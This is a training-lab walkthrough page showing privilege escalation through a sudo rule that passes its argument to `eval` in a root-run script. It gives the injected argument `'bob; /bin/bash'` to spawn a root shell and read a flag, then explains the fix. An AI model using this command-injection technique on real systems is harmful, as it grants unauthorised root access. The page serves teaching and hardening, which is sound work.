# C03 · Station E — eval · ★★★☆

> [[Chapter-03-Overview]] · Previous: [[C03-Station-D-Sudo-Wildcard-Symlink]]
> Host: `target-sudo` · script: `/opt/admin/add-contact.sh`

Sudo runs this script as root, and the script `eval`s your argument.

## Spot it

```bash
sudo -l
cat /opt/admin/add-contact.sh
```

The rule ends in `*` so sudo accepts any argument. The script assigns that argument and passes it to `eval`.

## Do it

```bash
sudo /opt/admin/add-contact.sh 'bob; /bin/bash'
id
cat /root/flag.txt
```

`bob` is the harmless half. The semicolon starts a second command. Quotes keep your shell from eating the semicolon before sudo sees it.

## Why

`eval` runs a string as shell. The string includes your argument. Sudo already made the script root, so the second command is root.

## Fix

Delete the `eval`. Print the name without sending it to a shell. Drop the `*` from the sudo rule if the script only needs one argument.
